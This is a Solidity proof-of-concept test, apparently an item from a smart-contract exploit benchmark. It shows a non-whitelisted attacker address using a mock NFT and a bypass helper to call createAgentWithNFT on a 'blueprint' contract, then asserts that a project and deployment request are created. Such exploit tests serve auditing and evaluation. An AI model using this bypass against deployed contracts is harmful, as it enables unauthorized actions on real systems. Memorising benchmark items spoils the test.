// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_96_L05_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        address attacker = address(0xBEEF);
        _attacker(attacker);

        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        nft.mint(attacker, 1);

        assertFalse(blueprint.isWhitelistUser(attacker), "attacker should not be whitelisted");

        bytes memory data = abi.encodeWithSignature(
            "createAgentWithNFT(bytes32,string,address,string,uint256)",
            projectId,
            "base64Proposal",
            address(0),
            "serverURL",
            uint256(1)
        );

        bool ok = _bypass("nonWhitelistedCreatesAgent", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        assertEq(blueprint.getLatestUserProjectID(attacker), projectId, "project not created for attacker");
        assertTrue(blueprint.getLatestDeploymentRequestID(attacker) != bytes32(0), "deployment request not created");
    }
}
